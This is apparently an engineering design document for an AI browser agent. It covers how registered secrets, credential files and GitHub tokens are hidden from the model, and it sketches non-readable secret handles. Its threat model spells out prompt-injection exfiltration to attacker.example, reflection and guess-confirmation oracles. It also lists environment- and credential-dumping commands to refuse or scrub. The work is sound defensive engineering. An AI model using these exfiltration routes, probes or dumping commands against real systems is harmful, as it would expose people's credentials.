# Idea: secrets an agent can use but never read

**Status: this file owns what the model can see of a secret; the handles are not started.** Written down on 2026-09-15
as an idea to come back to. Built since: the secret registry, scrubbed by value at every crossing (#1948, e8508959;
"The scrub as built", below), and the parts the table below marks built. The handles are not, and the sketch under
[Shape](#shape-a-sketch-unvalidated) is a guess to be argued with, not a design.

## What the model can see of a secret: the one table (2026-11-24)

A secret can reach a model in two ways: its VALUE turns up in text the model reads, or the model reads the FILE that
holds it. The two tables below say what the model sees for each, by surface and by platform, and what is built. Every
other spec keeps its mechanism and points here for the answer. Where another file disagrees with these tables, that
file is wrong and gets repaired. Read from main at 81192e50 and window-ml-host 0.10.0 (main at 9f99501), before
window-ml-host#58.

**A value in text.** A registered value is one in the registry ("The scrub as built": at most 64 entries, 8 to 512
characters, matched as written and in its JSON, percent, base64 and shell forms).

| Where the value would cross | What the model sees | State |
| --- | --- | --- |
| A tool result, the lines the loop appends, an `ml.sh` head and each `ml.sh.read` range, live output, a peek tail, a resumed history, the utility model's calls, what the run stores beside a result, a nested ask | `[REDACTED:<NAME>]` in place, and one count line on a tool result | built (#1948) |
| A model request a page started; an error answered to a page | a bare `[REDACTED]`, no name, no count | built (#1948) |
| What the person sends (the turn, a right-clicked element, attached text) | `[REDACTED:<NAME>]`, unless the person sent it as is | built by registered value (ruling 39); the shape detector is not |
| A session row leaving the worker (lists, search, the hub, the HUD) | `[REDACTED:<NAME>]` | built (ruling 61) |
| Bytes read from `/files` (`ml.fs`, Python's mount) | an occurrence of a registered value reads as its session fake, every other byte of a match as `*`, so sizes and offsets hold; a fake or marker written back to its own file is restored | built (#2205, rulings 100 and 101) |
| A file's NAME under `/files` that holds a registered value | the listing shows it with its registered values masked, as the file block of the turn does, and a shown name opens its file | built (#2166) |
| A GitHub token, registered or not | `[a GitHub token]`, by its shape, in what crosses the scrub (`scrubAll`, a tool result and an error bound for the model or a page, the stored render the sidebar and both exports draw), an `ml.sh.read` range that cuts it included, and in a file's name under `/files` (`maskName`); a file's bytes read from `/files` show it as `*`, and a live output's view (`forLive`) shows it until the step settles. Not in what the person or a page sends (the turn, its files' text, the page context, a page's own model request) until ruling 39's detector: "Known limits" below | built for those paths, the one pattern there is |
| Any other unregistered key shape (`sk-`, `AKIA`, a JWT, a PEM block, URL userinfo) | the value | not built (scrub PR 2; ruling 39's detector for the person's input) |
| A value in a password field of a page | the value | ruled (30), not built |
| A value of a hidden file that a program the person allowed prints | the value, unless it is registered | open design ("Open questions", below) |
| A value in an image; a value cut, reversed or encoded outside the forms above; a value under 8 characters; the model's own tool arguments | the value | stated limits |

**A file that holds secrets.** Three readers exist. The `/files` reader serves the browser's copy of a session's files
to `ml.fs`, Python's mount and the file browser. A program started through `ml.sh` is bound by the host's sandbox, which
differs by platform. A call run `host-plain` is bound by nothing.

| File | `/files` reader | `ml.sh` program, macOS (Seatbelt) | `ml.sh` program, Linux (bubblewrap, Landlock) |
| --- | --- | --- | --- |
| `.env`, `.env.*` (not the templates `.env.example`, `.env.sample`, `.env.template`) | name listed with `hidden: true`; a read is refused in words naming it as hidden; built (#2088) | name listed; read EPERM and write denied, at any depth | name listed; read EACCES and write EROFS at each root's TOP only, and `$HOME/.env`; `root/app/.env` is READABLE (the stated gap) |
| `.netrc`, `.git-credentials`, `.pgpass` | held at a root's top, as above | unreadable at any depth | held at each root's top and under `$HOME`; deeper, readable |
| Credential directories (`.ssh`, `.gnupg`, `.aws`, `.azure`, `.kube`, `.docker`, `.password-store`, Keychains, `.config/gh`, `.config/gcloud`) | not a default of the browser copy | unreadable at any depth | masked under `$HOME` only |
| `*.pem`, `id_*` and other secret-looking names inside a root | readable | READABLE; `rg pattern .` reads `root/key.pem` | the same |
| A path a `hide` policy matches | held like a dotenv file; built (#2088) | read and write denied, by a rule after the template allow; built (window-ml-host#58, released in 0.11.0, and #2155) | resolved against the tree when the call starts and each match masked, so a file made later is readable to that call; past 256 matches the spawn fails; built, as for macOS |
| A path a `show` policy matches | released, readable and writable | released by an allow after the denies, never over a credential directory; built, as above. A linked template (`.env` a symlink or hardlink to `.env.example`) was a DEFECT at host main 4e900a9d (the move-run lane's finding, 2026-11-29, checked by the coordinator): `show .env.example` released the template, which POLICIES.md, "Hiding files", refuses. Repaired on window-ml-host's main by its #63 (193ff160, 2026-12-01), not yet released: such a `show` is not applied unless every name reaching that file is shown, it is reported in `unappliedShows`, and the call still runs | not masked; built, as above. A linked template had the same DEFECT, here a read through `.env` reaching the unmasked template; repaired by the same #63. A GAP that remains on Linux: a call can rename or remove a held-name link in a writable root, and the template reads as ordinary from the next call on (that call's own read is refused); window-ml-host#64 |
| A held path NAMED in a call's marked path argument | not applicable | the call asks; approved, that path's READ is re-allowed for that call, and nothing else | the call asks; approved, the path is readable. Two DEFECTS at host 0.10.0 (the files-host lane's reading of `src/sandbox.rs`, 2026-11-24; the second checked by the coordinator): a named file at a root's top is also WRITABLE, and a named file under a credential directory unmasks the WHOLE directory for that call (`~/.ssh/id_ed25519.pub` named, the private key readable). Both are repaired on window-ml-host's main by its #59 (50430e62, 2026-11-24): a named secret opens only itself, for reading only. Released in 0.11.0 |

- **A hidden file's NAME is listed everywhere, and its content nowhere.** That is Shane's position (2026-11-24): the
  model should know a `.env` exists. No reader leaves the name out.

- **A secret-looking name that is not held is flagged, never hidden.** The host's name check (`secret` on a path
  argument: `.env`, `*.pem`, `id_*`, `.ssh/` and the rest of `SECRET_PATTERNS`) makes a call that NAMES such a path
  ask. It does nothing for a program that walks to the file.

- **Who may free the ask on a named held path.** As built, the read is outside the free tier and a policy may answer
  it. As ruled (34; [`POLICIES.md`](POLICIES.md), "Hiding files"), no `allow` policy frees it and the durable way is a
  `show` entry. The ruled form lands with the host half of the hide list.

- **One secret does reach a process today.** A credentialed `gh` call gets the person's GitHub token as `GH_TOKEN`
  from the host ([`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md), "The credentialed profile"). It always asks, the worker
  never holds the value, and a printed token is scrubbed by its shape.

- **The masked state is ruled and not built** (ruling 113, 2026-11-24; "A masked file", at the end of this file). When
  it is built, the dotenv row above changes on every reader: the name is listed, a read gives the keys with each value
  replaced, a write through the extension's own code puts the real values back, a program the person allowed reads the
  real file, and every other program reads the masked copy or is refused. Until then the row stands as written.

**Where each part's detail lives.**

| Part | Owner |
| --- | --- |
| The registry, its forms, each crossing, the limits | this file, "The scrub as built" |
| `hide` and `show` entries, the defaults' ids, which entry wins, the card and the command | [`POLICIES.md`](POLICIES.md), "Hiding files" |
| What the sandbox holds on each platform, and each gap | window-ml-host's SANDBOX.md; the `hiddenSecrets` and `secret` facts in its PROTOCOL.md |
| The `/files` reader, its length-keeping mask, hidden files in a backup | [`FILE_ATTACHMENTS.md`](FILE_ATTACHMENTS.md) |
| The credentialed `gh` call | [`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md) |
| A value typed into a prompt (`getpass`, a program's stdin) | [`SHELL_INTERACTIVE.md`](SHELL_INTERACTIVE.md), with the answers in "Amendments", below |

**What each ruling's state is.** Built: the registry scrub (#1948), ruling 39's scrub of the person's input by
registered value, ruling 61 (session rows), ruling 34's entries in the extension's readers (#2088). Not built: the
handles; the key-shape patterns but the GitHub token's; rulings 30 (page password fields), 32 (hash-only entries), 33
and 94 (the inbox item), 93 (personal details), 100 and 101 (the write-back), 113 (the masked file); ruling 34's host
half.

## The idea

Let an agent act with my credentials (an API token, a session) without the credential ever entering its context,
its tool results, the run log or an export. The model gets a handle it can pass to the places that need it, and
there is no operation that turns the handle back into the secret.

The browser already has this shape: a WebCrypto `CryptoKey` created with `extractable: false` can sign and decrypt,
and no API will hand you its bytes.

It came out of the read-only `exec` dialect ([`docs/dev/readonly-exec.md`](../dev/readonly-exec.md)), where what a
script can express is already the permission. A secret handle is the same move for authority: what the dialect
cannot say, the model cannot do.

## Threat model first

Hiding the value is the easy half. These are the ways a secret leaks anyway, and a design is only as good as its
answer to each.

1. **Exfiltration by destination.** `send({ auth: handle, url: "https://attacker.example/" })`. If the model chooses
   where the credential goes, it is gone, and a prompt injection on the page is exactly what would ask for that. A
   secret has to be bound to where it may be sent, the way `FETCH_SHEET` is hard-locked to `docs.google.com`.
2. **Reflection.** The legitimate destination sends it back: an endpoint that echoes request headers (httpbin's
   `/headers`), an error saying `invalid token ghp_…`, a debug field. The response lands in the model's context. A
   scrubber can remove the exact value and its common encodings (base64, URL-encoding), but a partial or transformed
   echo gets past it: redaction lowers the rate, it does not close the hole.
3. **Authority, not value.** An agent that cannot read a GitHub token can still delete a repository with it. Hiding
   the value does not limit what the value can do. The grant has to be attenuated: which origin, which methods,
   which paths, perhaps read-only.
4. **The page world.** `window.ml`, the read-only dialect and an approved `exec` all run in the page's main world,
   which a hostile page owns: it can patch `fetch`, read any object reachable from a global, and watch outgoing
   requests. So the secret can never be in the page, not even inside a closure. It stays in the service worker, and
   the request that carries it is made there.
5. **Oracles and side channels.** A response that differs by some property of the secret (its length, a prefix
   match on a lookup endpoint) leaks bits over several calls. Unlikely for bearer tokens, worth a sentence per API.
6. **Forged handles.** If a handle is just a name (`"github"`), the model can write one. That is only safe if the
   authority lives in the run's GRANT rather than in the handle: a forged handle then reaches only what the run was
   already allowed to use.

## Shape (a sketch, unvalidated)

- **Secrets live only in the service worker**, stored when I add them, each with a scope written at the same time:
  exact origins, allowed methods, path prefixes, and where it goes in the request (`Authorization: Bearer …`, a
  header name, a cookie).
- **A run is granted secrets by name**, the way a run is given tools today. The grant is what carries authority; the
  handle the model sees (`ml.secret("github")`) is an empty, frozen, null-prototype object holding no data, so
  `JSON.stringify`, `Object.values`, spread and string coercion have nothing to find.
- **The only sink is a background fetch**: something like `ml.fetch(url, { auth: handle })`. The worker checks the
  URL against the secret's scope, injects the credential, makes the request, scrubs the response, and returns it.
- **Approval** does not fit the dialect's rule, because a request has effects. It needs a third category: an effect
  through a declared, scoped capability. Asked once per run and secret, perhaps, and then free inside the scope.
- **Logs and exports** show the handle as `[secret: github]` and never the value, on every surface, including the
  raw model-facing view AGENTS.md requires.

## How it meets the other specs (2026-10-15)

The idea was written before policies, the effect algebra, the process host and the Python dialect existed on paper. Each
of them has a place for it, and together they answer parts of the threat model above.

- **A secret's scope is a policy.** The origins, methods and path prefixes written when the secret is stored are a
  predicate over a call's resolved facts, attached to the secret and evaluated like any other
  ([`POLICIES.md`](POLICIES.md)); it is the fifth hand-rolled grant store in that spec's table. Attenuation (threat 3)
  is then the same mechanism as every other "decide this without asking": a person narrows a scope the way they narrow
  a policy, on the one page that lists them.
- **In the effect algebra a secret is a resource with one operation.** `use(secret(name))` exists; `read(secret(name))`
  does not, in any vocabulary ([`EFFECTS.md`](EFFECTS.md)). A policy can see that a call carries a secret
  (`c.effects.uses("github")`) and bind it to a destination, which is threat 1 as a set predicate. A file the host flags
  as secret-looking is `read(fs(path))` with `secret: true`, inside no bound at all, the sandbox's included, because
  the harm is disclosure and no enforcer bounds that.
- **Processes are a sink**, and the biggest one ([`SHELL.md`](SHELL.md), "Security invariants"). A script names the
  handle in `env` (`{ GITHUB_TOKEN: ml.secret("github") }`); the policy sees the NAME; the host injects the value at
  spawn, into the environment or a credential helper, only for a program whose manifest may receive that secret.
  Reflection (threat 2) is answered by scrubbing the registered values from a process's output before any script or
  model reads it (`scrubSecrets` in `src/secret-scrub.ts` is the existing form of this, for the backend's own secrets).
  AMENDED 2026-11-17 (the coordinator's call, under ruling 18's order): the scrub sits in the WORKER, not the host, so a
  registered value can pass between the stages of a pipe on the host, and the host's `sha256` and `size` are over the
  raw bytes ("The scrub as built", below). A program whose manifest says it `echoes` its environment is refused with a
  secret present ([`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md)); that refusal lands with the handles slice, since until
  then no REGISTERED secret can reach a process (the one value a process is handed is the GitHub token of a
  credentialed `gh` call, which the host holds and the worker never does; the table at the top). In host mode the person's own credential files and helpers are on disk,
  which the secret path flag and the scrubbed environment are for.
- **A secret lives beside its sink.** The worker holds the ones `ml.fetch` injects; the host holds the ones processes
  need (the OS keychain is the natural store); a handle names a secret wherever it lives, and the grant is evaluated
  where decisions are made, in the worker. The value never travels to a place that only decides.
- **On the wire a handle is a tagged name**, `{ "$secret": "github" }`, and never a value in either direction
  ([`ML_WIRE.md`](ML_WIRE.md)). Threat 6 (forged handles) is answered as the sketch hoped: the authority is the run's
  grant, so a forged name reaches only what the run already had.
- **In the Python dialect a handle is a receiver kind with no attributes and no methods**, whose `repr` is
  `[secret: github]`, passable only to an `ml` member whose manifest lists `use(secret)`
  ([`PYTHON_DIALECT.md`](PYTHON_DIALECT.md)). The persistent namespace holds the handle, never a value, because the
  value never enters any Python process. The JS dialect gets the same kind, and a script that names `ml.secret` never
  runs in the page's main world (threat 4), by the rule that already routes `ml.current` and `ml.sh` to an isolated
  world (`execNames` in `src/sw/exec-routing.ts`).
- **The backend's own URL and key are the built-in secret**, already handled this way: never to a page or the model
  (`src/sw/sw-scrub.ts`), never to a process.

## Scrubbing is by VALUE, in the harness, and says when it fired (2026-10-21)

From an incident on the GPU box the same day (the mlbox session's report): an agent read a container's environment
through a filter it wrote itself, `grep -vi "pass\|key\|token"`, and a live password printed anyway, because it sat in
the VALUE of a variable whose name gives no hint, inside a URL's userinfo (`...=tasmota@http://user:password@host`).
The value was in a gitignored `.env` the whole time. What that fixes in this spec's wording:

- **A denylist of NAMES written by the agent per command is the wrong layer.** Secrets hide in values of harmless keys
  (URLs, DSNs, connection strings, command lines), and a one-off filter under time pressure misses them. The scrub
  belongs between a tool's raw output and anything that reads it (the model, a pipe, a log, an export), and it never
  depends on the agent remembering. `scrubSecrets` already sits there for the backend's own secrets; the rule is that
  it takes a REGISTRY (every value the person marked secret, from a listed `.env`, the keychain, a handle's value) and
  runs on every tool result, file read and process output, matching the value and its obvious encodings (URL-encoded,
  base64, JSON- and shell-escaped). By value there are no false negatives for a known secret.
- **Patterns are the second line, for what nobody registered**: URL userinfo (redact the password, keep the host),
  `Authorization: Bearer|Basic`, the common key shapes (`sk-`, `ghp_`, `AKIA`, a JWT, a PEM block), `password=` and
  `secret=` pairs, a high-entropy token beside a credential word. Lower precision, so a match is replaced with a
  placeholder, never a refused call.
- **Commands that dump an environment are known to the manifest**, which is what `echoes` already says
  ([`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md)): `env`, `printenv`, `set`, `docker inspect`, `docker exec … env`,
  `/proc/*/environ`, `ps e`, `systemctl show -p Environment`, `kubectl get secret`, `git config -l`, a read of a `.env`
  or a credentials file. Refused with a secret present, scrubbed otherwise; a manifest that misses one is a finding.
- **A registered value in a tool's INPUT is flagged too**: the command line is logged as well, so a secret belongs in a
  handle or a temporary env file, never in argv.
- **The output says it was touched**: `[REDACTED:PLUG_PASSWORD]` in place, and "1 secret redacted (PLUG_PASSWORD)"
  appended, name and count only, never the value, so the model does not conclude the value is absent. The check "does
  this output contain secret X" is offered as a count, which is the practice that was already in use by hand.
- **The same scrub runs on persisted transcripts and exports**, so an unregistered secret that slipped through is fixed
  after the fact: register the value, re-scrub what is stored, report which sessions held it, and the person decides
  on rotation.

The test that discriminates: `FOO_SOURCES=a=x@http://u:REALSECRET@10.0.0.1` with `REALSECRET` in a registered `.env`
comes out redacted by value; the same line with it unregistered comes out redacted by the userinfo pattern. Not
built; this is the shape the scrub grows into, recorded so the next builder does not start from a name list. Being
built, 2026-11-17: "The scrub as built", below.

## The scrub as built (2026-11-17)

The order is Shane's (ruling 18: H10, containment, this scrub, H11 to H16, handles last). The worker seat, the
registry's source and the bounds below are the coordinator's calls, 2026-11-17, under that order. Two PRs: the registry
by exact value first, the key-shape patterns second, each pattern on by default only with a false-positive rate measured
on real captured output in its PR.

- **The seat is the worker.** Every text that crosses from the worker into a script or the model passes one scrub,
  [`forModel`](../../src/sw/sw-scrub.ts) extended with the registry:
  - a tool result, at the agent loop's hook ([`agent-loop.ts`](../../src/agent/agent-loop.ts), `deps.forModel`), in
    the worker-hosted loop;
  - a page-started model request, where it leaves the worker for the backend
    ([`background.ts`](../../src/background.ts), `FETCH_LLM` and the stream port, keyed on the sender, never on anything
    the page says): no registered value leaves the worker to a model backend in a page-started request. Every message
    role is scrubbed, the user's included (the page composed all of them), with a bare `[REDACTED]`, no name and no
    count line, so a registered name never reaches the model a page drives, and nothing is reported back to the page: no
    count, no flag, no difference in an answer. This covers the page-hosted loop
    ([`ml-agent-run.ts`](../../src/ml/ml-agent-run.ts)), whose scrub cannot run in the page (threat 4); a page-reachable
    scrub message would be an oracle and does not exist (the coordinator's call, 2026-11-17, under ruling 18's order);
  - the lines the loop appends after that hook (the `@tool:` line, the cut line, the budget line);
  - an `ml.sh` output's head and every `ml.sh.read` range, where they cross from the worker into the script
    ([`sh-call.ts`](../../src/shell/sh-call.ts) `headText`, [`sw-shell-call.ts`](../../src/sw/sw-shell-call.ts)), and
    the run's token store keeps the scrubbed head: a script never holds a registered value, so nothing it returns,
    logs or passes on can carry one. A `python_exec` cell reaches `ml.sh` only over the `ml` wire, whose `sh.run` and
    `sh.read` members call the same two functions ([`sw-ml-wire.ts`](../../src/sw/sw-ml-wire.ts)), so it meets the
    same two crossings and no other;
  - a tool's live output to the sidebar (`streamOutput`, emitted before the hook and kept in the JSON export): the
    text so far, scrubbed whole at each delta, its tail held back as a head's is;
  - a running call's peek tail, which reaches the model through `forModel` already (the task's tail and its stored
    value, [`sw-shell-call.ts`](../../src/sw/sw-shell-call.ts) `peekTail`, and the task messages);
  - a resumed run's history ([`forModelHistory`](../../src/sw/sw-scrub.ts)), so a value registered after a session
    was stored is scrubbed from what a resumed model is sent, though the stored session still holds it;
  - the utility model's calls ([`forModelMessages`](../../src/sw/sw-scrub.ts), on `utilityCall`): a session's title,
    made from its task, and every `side.call`, in every role, on copies; the call is not sent when the registry cannot
    be read;
  - the run log's `key`, which keeps an error's raw text for extension pages: the registry's values are scrubbed from
    it, and the backend's own URL, key and filter stay there as today;
  - what the run keeps beside a tool result (`forStored`, the loop's `scrubStored`): the tool's Out render, which the
    sidebar and both exports draw, and so a pointer's fuller capture, which a later `@tool:` read hands a script or the
    model. Every string in it is scrubbed as the result is, without the count line; image data is not scanned;
  - the tool's In render, each place it is emitted: the in-flight step's (`preIn`), the approval card's and the settled
    step's. A page-side render copies page text into it (an element's accessible name or text as an action's `target`,
    an `elements` In's `items[].text`), and a fetch's redirected URL, a new tab's address, a setting card and a package
    card are written there too. The whole descriptor crosses `forStored`, failing closed to none. A step stored before
    this: "Sessions stored before this", below;
  - a nested ask as the step's event keeps it ([`sw-asks.ts`](../../src/sw/sw-asks.ts), `forStored` through
    `AskRun.keep`, ruled 2026-11-19): its facts, why it asks, the person's note and the call's outcome, each failing
    closed to withheld. The session server and so the chat page, the phone and a backfill, the store, the DevTools
    ring, the cross-page replay and both exports hold that copy, a registered value as `[REDACTED:<NAME>]`. The raw
    facts of an ask still waiting reach only the live card the person answers from (the page's card and overlay, a
    DevTools panel already open) and are dropped when it settles; an export taken while it waits leaves its facts out.
    A policy judges the raw facts, held in the worker's memory; `run.approvals` and the external approver read the kept
    copy. A nested ask offers no "remember", and its run-log records carry only its kind and seq. A step an older build
    stored with its ask's raw facts is scrubbed as it is read back from the store, which is not rewritten;
  - an error answered to a page (`forPage`): every string under an error key, at any depth beneath it, the config's
    secrets and then each registered value as a bare `[REDACTED]`, so a page never learns a name. It waits for the
    registry and fails closed to "The request failed."
- **The host does not scrub.** A process's held output stays its raw bytes, so a registered value can pass between
  the stages of a pipe on the host (an OS pipe, which never crosses into the worker); it is scrubbed before any script
  or model reads it. `done`'s `sha256` and `size` are over the raw bytes. A scrubbed read says so: a text range comes
  back with its matches replaced, a binary range as scrubbed bytes with `scrubbed: <n>` (registered matches and GitHub
  tokens alike), and either may be shorter or longer than `length`.
- **A cut never lets a prefix through.** A read range is fetched with a margin of the longest registered form or config
  field's form, and never less than the longest GitHub token (266 characters), on each side and scrubbed whole, and a
  match that overlaps the range is replaced where it overlaps: a registered form, a config field's form, or a GitHub
  token matched by its shape. For the token the margin is exact: a character is masked when a match starting in the 265
  characters before it reaches it, and the 39 after it decide whether one does (a `gh?_` prefix starting at it and its
  body's least, 4 + 36 − 1; `github_pat_` needs 32; 38 leave a match undecided, a row shows both), so a scan that sees
  266 on each side masks every character of the range as the one pass does, wherever it starts
  (`tests/secret-registry.test.mjs`, "githubTokenSpans is the union…", checks it from every seventh start of 153 texts).
  The margin's bound: a registered form is at most 4,608 characters (a 512-character value percent-encoded, 9 for each
  character of three UTF-8 bytes); a config field has no length bound, so a read whose margin would leave under 4,096
  bytes of the host's 512 KiB cap is refused, closed (`SH_READ_MIN`), naming no part of the value, which takes a config
  value of about 29,000 characters. A cut ml.sh head is cut on its RAW text (`heldCut`): before a suffix that begins a
  registered form, a config field's form or a GitHub token (any part of its prefix, or the prefix and a body short of
  the shape's least), before a GitHub token that reaches its end (its body may go on), and before any hit of any shape
  the cut would split. Its `complete` is false. A cut head also stops before a character the cut split. Its note, `…
  [first <N> of <size> bytes]`, gives N as the raw offset where the head's text ends, so an `ml.sh.read` from N returns
  what was held with the rest, and the head and one read from N to the end, joined, read as the whole output scrubbed in
  one pass. That equality was stated once before and was false, so it rests on rows, not on the argument: a property row
  over 80 seeded outputs cut at the head (`tests/secret-scrub-crossings.test.mjs`), mixing registered values that
  overlap one another and the tokens, the config's API key and its fronts, tokens with fresh 36-to-55-character bodies,
  `github_pat_` tokens whose bodies hold other prefixes, reviews-1's nested probe with its lengths drawn, `gh`, `]` and
  one-to-four-byte characters at the cut, with no seed shape excluded, and every other seed cut 300 to 420 characters
  into its tail so the read's window starts among the tokens; it fails with the token's hold, the config's hold or the
  config forms in the read's scan removed, and with the token matched by a scan from the left; a row for a cut inside
  the config's API key, at five depths; and a row that a head is never cut strictly inside any token match of the whole
  text, at every cut of 41 texts with nested prefixes. The hold has no bound but the head itself: the cut moves back
  past every hit it would split, so an output that is one merged span from its first byte (a registered `abababab` in
  `ab` printed 40,000 times) holds the whole head, N is 0, the head is empty, and reads from 0 make progress by raw
  bytes. Two reads that meet inside a hit each write its marker.
- **One scan of the raw text.** Every hit of every shape is found on the text as the tool wrote it, never on another
  shape's output: each registered form at every place it occurs, each config field's form, and the GitHub token by its
  shape. No character inside any hit reaches the result. Hits that overlap merge into one span, which writes the marker
  of each hit no other hit in it covers (of hits with one span, the token's, then a config field's, then a registered
  form's), each marker once, in span order: a registered value whose last characters are a token's `gh` reads
  `[REDACTED:<NAME>][a GitHub token]`. `forModel`, the page's, the stored and the composed scrubs (`scrubAll`) and an
  `ml.sh.read` range (`scrubRange`, which scans the config fields' forms too and writes the markers of a merged span's
  hits that overlap the range) apply it. The config fields' forms `scrubRange` scans are read in the worker
  (`configSecrets` in `shRead`, `src/sw/sw-shell-call.ts`); no config value or form crosses to the process host, which
  is sent only the read's pointer, offset and length, or to a page. `scrubRegistry` applies it to the registry alone,
  and a file's name under `/files` (`maskName`) to the forms and the token. A config field's case-insensitive form is
  compared as the `gi` regular expression of the old scrub compared it, one code unit for one, so every offset holds
  (`foldCase`, ECMA-262's Canonicalize for a pattern with no `u` flag: a code unit's upper case, kept as it is when that
  is not one code unit or would map a non-ASCII character to ASCII; `ς`, `σ` and `Σ` match one another, `İ` and the
  Kelvin sign only themselves, and an astral letter only in its own case). A row enumerates it: every BMP code unit,
  each as a `gi` regular expression with no `u` flag built as the old scrub built it, run over all 65,536 and compared
  with the fold (`tests/secret-registry.test.mjs`, "foldCase: two code units fold equal exactly when one…"). Lowering
  the whole text with `toLowerCase` made `İ` two code units and moved every later hit. Before this, tokens and config
  fields were replaced first and the registry read that output, so a value whose end was a token's front showed its
  front, and two registered values that overlapped showed the second's remainder; and a read's range scan matched no
  config field, so a token whose body ended in a config form's first characters left the rest of the form to a later
  scrub that no longer saw it whole. Its cost, measured on 1 MiB with 20 registered values (80 forms) and 13 config
  forms, in one run on 2026-12-03 with the token matched at every offset: 9.9 ms for the scan against 10.4 ms for the
  sequence it replaces, and 5.4 ms against 5.8 ms for a 512 KiB range. The token's match is linear; its worst text found
  is a MiB of `g`, every character a prefix to try, at 18.8 ms. Text stored before the one scan keeps what the old scrub
  left (the upgrade). A resumed history's tool results and the model's replies go through `forModel` again
  (`forModelHistory`), so a token the old word boundary let through is marked on the way to the model. The stored
  session is not rewritten, a stored render is not scrubbed again on read, and a session row (`session-row-scrub`,
  `scrubRegistry`) never matched tokens.
- **The GitHub token's shape** (`GITHUB_TOKEN_SHAPES` in `src/secret-scrub.ts`, the one source for the match and the cut
  head's hold) has no word boundary on either side: a letter, digit or `_` glued before `gh` or after the body, or a
  registered value replaced there, no longer lets a token through. A match is a prefix and its body's run, up to 255
  characters, starting at ANY offset, and what is masked is the union of every match (`githubTokenSpans`; touching
  matches join, and each joined run reads as one `[a GitHub token]`). A scan from the left, resuming after each match,
  depended on where it started: a `github_pat_` body takes `_`, so it may hold another `github_pat_` or `ghp_`, and a
  read whose window started inside the first token matched the nested one and passed over a `ghp_` prefix, whose body
  then showed (reviews-1's probe on #2249, 77 characters); two `gh?_` tokens glued read as one body up to the second's
  `_`, and the one pass itself showed the second's body. The union depends only on the text within the margin of each
  character (above), so the one pass, a cut head and any read mask the same characters. Its price, measured on
  2026-12-03: on 309 MB of package text (16,180 files) nothing matches, as before; on random base64url, the common text
  with `_` and long runs of letters and digits, 0.12 times a MB (8 in 67 MB; the expected rate is 0.095, from 1/64² for
  `gh`, 5/64 and 1/64 for `[pousr]_`, and (62/64)³⁶ for the body), the same matches and characters a scan from the left
  finds there, each a 40 to 266 character stretch of the blob read as `[a GitHub token]`. The union adds characters only
  where a second prefix starts within a match's reach. A run of body characters longer than 255 after one prefix reads
  as the marker and then the rest of the run. The `/files` mask uses the same match at the same price: a file's bytes
  read from `/files` (`maskSecretBytes`) and its name (`maskName`).
- **The registry**, by name and value, is `ml_secret_registry` in `chrome.storage.local` (never sync), declared in the
  state registry beside its store. It is class secret under [`MODEL_SETTINGS.md`](MODEL_SETTINGS.md) ("Not settings,
  never writable"): never in `GET_CONFIG`, `ml.settings()` or an answer to any page-reachable message, never written by
  `change_setting`, and not a key of `MlConfig`. The person adds an entry in the DevTools Settings panel, through a
  message only an extension page may send; the panel gets names and a count back, never a value. The backend's own
  URL, key and model filter stay the built-in entries (`secretsOf`). Bounds, each refused when an entry is added:
  at most 64 entries; a value of 8 to 512 characters (a shorter one would match ordinary text, and the margins and
  the base64 forms grow with a longer one); a NAME matching `[A-Z0-9_]{1,40}`, since it is written into model-facing
  text. `ml_secret_registry` is in no backup, export or archive-folder file (the backup inventory classes it `never`),
  the state inspector shows its names and a count, never a value, and the housekeeping log records a read of the store
  that failed (`secrets`/`registry-unreadable`), with no name and no value.
- **Before the registry is read, no crossing reads it as empty.** The worker starts the read when it starts. A crossing
  that can wait (a tool result, a page-started request, an `ml.sh.read` range) awaits it; one that cannot (a live
  output's delta, the loop's appended lines, the run log's `key`) shows nothing, or a held-back line, until it is done.
  A store that cannot be read fails each waiting crossing closed and is read again by the next one, and a change the
  store reports while the first read is in flight wins over that read.
- **The forms matched** for each value: as written, JSON-escaped, percent-encoded, base64 (standard and URL-safe, at
  each of the three byte alignments a value can take inside a longer base64 run) and shell-escaped (single-quoted with
  `'\''`, and backslash-escaped).
- **The output says it was touched.** Each match becomes `[REDACTED:<NAME>]`, and the tool result ends with one line,
  `1 secret redacted (PLUG_PASSWORD)`, names and a count, never a value. What the run stores and exports is what the
  model saw, so the sidebar (its live output included), the run log and both exports never hold a registered value
  that arrived after it was registered.
- **Known limits**: `forLive` applies the registered forms only, so a GitHub token that is not registered shows in a
  live output's stream until the step settles (the settled step, what is stored and what the model reads carry
  `[a GitHub token]`); ruling 39's shape detector is where that is repaired; images; what the person or a page sends
  is scrubbed by registered value only (ruling 39, PR 1: the
  turn's words, a right-clicked element, its files' text and the page context a run starts with, behind
  `scrubPersonInput`), so a token in it that is neither registered nor the extension's own key reaches the model until
  the shape detector (ruling 39, PR 3); a value that was transformed or only partly echoed (threat 2); a value
  registered after a session stored it (re-scrubbing stored sessions is a later slice); a GitHub token's body in a
  session stored before the one scan, where a registered value ending in the token's first letters was glued to it
  (`Secret-77gh` before `ghp_…`): the old scrub stored `[REDACTED:<NAME>]p_<body>`, which no shape matches any more, so
  a resume sends the body to the model; deleting the session clears it; anything a pattern does not know until PR 2 (the
  one pattern applied today is the GitHub token's shape, `githubTokenSpans` in `src/secret-scrub.ts`); a
  script or model that already holds a guess can confirm it, by echoing the guess and seeing the marker, and attempts
  are unbounded, so any value the model can enumerate (a dictionary word, a default credential, a name plus a year, a
  known-format token) is recoverable in a single call: the 8-character floor is a dictionary bound, not a length bound
  (Shane, 2026-11-25, under ruling 113, whose mask widens the values this tests and not the mechanism); the model's own
  tool arguments, which are not scrubbed; an approved page that drives a model can confirm a full guess it already holds
  if the model repeats the marker, and learns no name; the page-world tool results of a page-hosted run stay the page's
  own and are not scrubbed for the page; a page whose own text comes back in an error (a refusal that quotes what it
  refused) can confirm that a guess equals a registered value, by seeing `[REDACTED]` where its text was, though never
  which one; a registered value at rest in the value store behind a pointer (a `fetch_url` page's whole text, a stored
  table) until PR 2 scrubs it where it is written: every model-bound read of it (a `@tool:` read, a pipe's head, range
  or grep, the output of a script that called `ml.dereference`) crosses the scrub, so what remains is the value at rest
  (code reads it faked since ruling 133, so what a script transforms before printing is the fake: "What the worker
  serves to code is faked (ruling 133)" below); a registered value inside an answer's `data`
  to a page (anything not under an error key) is not scrubbed, since the data is the handler's answer and only the error
  text is the worker's own; `GET_CONFIG`'s answer to a page is not run through the registry, by design, since what keeps
  a secret out of it is `publicConfig`'s fixed key list (`redteam-lifetimes-config.test.mjs`,
